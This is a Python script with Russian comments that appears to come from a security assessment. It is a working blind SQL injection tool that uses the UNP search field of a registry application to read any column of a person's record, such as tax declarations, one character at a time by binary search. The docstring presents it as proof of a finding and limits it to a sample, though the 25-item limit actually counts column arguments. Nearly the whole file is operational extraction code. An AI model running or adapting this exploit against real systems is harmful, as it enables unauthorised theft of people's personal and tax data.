"""Чтение полей субъекта через тот же слепой канал (F-14).

Канал — подстановка в поле УНП запроса поиска. Условие выполняется как
скалярный подзапрос по любой таблице схемы, поэтому строку субъекта можно
прочитать из таблицы, где есть его УНП: DECLARATION — декларации, и другие
таблицы реестра. Инструмент нужен для доказательства: объём утечки шире,
чем ФИО и УНП, которые видны в ответе приложения.

Инструмент работает с выборкой (по умолчанию — один субъект): массовое
извлечение персональных данных не требуется для обоснования находки.

    python3 person.py ТАБЛИЦА УНП                 — все колонки строки
    python3 person.py ТАБЛИЦА УНП КОЛОНКА ...     — выбранные колонки
    python3 person.py list ТАБЛИЦА                — колонки таблицы
"""
import json
import os
import sys
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from inventory import (  # noqa: E402
    ALPHABET,
    CACHE,
    DATA,
    GATE,
    chunk_cond,
    chunk_size,
    count_of,
    fits,
    truth,
)

ROOT = os.path.abspath(os.path.join(os.path.dirname(os.path.abspath(__file__)), '..', '..'))
MAX_SUBJECTS = 25


def _search_code(inner, pos, lo, hi):
    """Двоичный поиск по ASCII-коду символа."""
    while lo < hi:
        mid = (lo + hi) // 2
        GATE.wait()
        if truth('ASCII(SUBSTR(%s,%d,1)) BETWEEN %d AND %d' % (inner, pos, lo, mid)):
            hi = mid
        else:
            lo = mid + 1
    return lo


def ascii_char_at(inner, pos):
    """Символ по ASCII-коду: сначала узкий диапазон, при промахе — широкий."""
    probe = 'ASCII(SUBSTR(%s,%d,1)) BETWEEN %%d AND %%d' % (inner, pos)
    if not fits(probe % (32, 126)):
        return None
    GATE.wait()
    if truth(probe % (32, 126)):
        code = _search_code(inner, pos, 32, 126)
    else:
        if not fits(probe % (127, 1103)):
            return None
        GATE.wait()
        if not truth(probe % (127, 1103)):
            return None
        code = _search_code(inner, pos, 127, 1103)
    if 32 <= code <= 126 or 160 <= code <= 1103:
        return chr(code)
    return None


def count_smart(inner):
    """Числовое значение: грубый порядок, затем двоичный поиск."""
    hi = 0
    for bracket in (10 ** 9, 10 ** 6, 10 ** 3, 10 ** 2, 10, 1):
        GATE.wait()
        if truth('(%s) BETWEEN 0 AND %d' % (inner, bracket)):
            hi = bracket
            break
    lo = 0
    while lo < hi:
        mid = (lo + hi) // 2
        GATE.wait()
        if truth('(%s) BETWEEN %d AND %d' % (inner, lo, mid)):
            hi = mid
        else:
            lo = mid + 1
    return lo


def chunk_char_at(inner, pos):
    """Символ кусочным перебором: работает при длинных именах колонок."""
    if not fits(chunk_cond(inner, pos, ['A'])):
        return None
    for alphabet in (ALPHABET, ALPHABET + [' ', '.', '-']):
        size = chunk_size(inner, pos, alphabet)
        for i in range(0, len(alphabet), size):
            chunk = alphabet[i:i + size]
            GATE.wait()
            if not truth(chunk_cond(inner, pos, chunk)):
                continue
            lo, hi = 0, len(chunk) - 1
            while lo < hi:
                mid = (lo + hi) // 2
                GATE.wait()
                if truth(chunk_cond(inner, pos, chunk[lo:mid + 1])):
                    hi = mid
                else:
                    lo = mid + 1
            return chunk[lo]
    return None


def read_text(inner, maxlen=64):
    """Значение поля как текст."""
    probe = 'ASCII(SUBSTR(%s,1,1)) BETWEEN 32 AND 126' % inner
    if fits(probe):
        chars = []
        for pos in range(1, maxlen + 1):
            ch = ascii_char_at(inner, pos)
            if ch is None:
                break
            chars.append(ch)
        return ''.join(chars)
    chars = []
    for pos in range(1, maxlen + 1):
        ch = chunk_char_at(inner, pos)
        if ch is None:
            break
        chars.append(ch)
    return ''.join(chars)


def read_number(inner):
    """Числовое значение поля."""
    return count_smart(inner)


def is_numeric(table, unp, column):
    """Числовое ли поле: LENGTH() над числом роняет запрос."""
    inner = "(SELECT %s FROM %s WHERE UNP='%s')" % (column, table, unp)
    cond = 'LENGTH(%s) IS NOT NULL' % inner
    if not fits(cond):
        return True
    GATE.wait()
    return not truth(cond)


def read_field(table, unp, column):
    """Значение одного поля строки субъекта."""
    inner = "(SELECT %s FROM %s WHERE UNP='%s')" % (column, table, unp)
    null_cond = '(%s) IS NOT NULL' % inner
    if fits(null_cond):
        GATE.wait()
        if not truth(null_cond):
            return None
    if is_numeric(table, unp, column):
        return read_number(inner)
    return read_text(inner)


def table_columns(table):
    """Колонки таблицы из кэша инвентаризации."""
    with open(CACHE, encoding='utf8') as fh:
        cache = json.load(fh)
    entry = cache.get('tables', {}).get(table.upper(), {})
    return entry.get('columnNames') or []


def cmd_list(table):
    names = table_columns(table)
    print('\n'.join(names))
    return names


def cmd_read(table, unp, columns):
    names = columns or table_columns(table)
    if not names:
        print('колонки неизвестны: сначала inventory.py columns %s' % table)
        return []
    out = {}
    with ThreadPoolExecutor(max_workers=8) as pool:
        values = list(pool.map(lambda c: read_field(table, unp, c), names))
    for name, value in zip(names, values):
        out[name] = value
        print('  %-32s %s' % (name, value), flush=True)
    return out


def main():
    if len(sys.argv) < 3:
        print(__doc__)
        return
    mode = sys.argv[1]
    table = sys.argv[2].upper()
    if mode == 'list':
        cmd_list(table)
        return
    unp = sys.argv[3]
    if len(sys.argv) > 4 and len(sys.argv) - 3 > MAX_SUBJECTS:
        print('слишком много субъектов: инструмент работает с выборкой до %d' % MAX_SUBJECTS)
        return
    columns = sys.argv[4:] or None
    values = cmd_read(table, unp, columns)
    os.makedirs(DATA, exist_ok=True)
    path = os.path.join(DATA, 'subject_%s.json' % unp)
    with open(path, 'w', encoding='utf8') as fh:
        json.dump({'table': table, 'unp': unp, 'fields': values}, fh,
                  ensure_ascii=False, indent=1)
    print('записано: %s' % path)


if __name__ == '__main__':
    main()
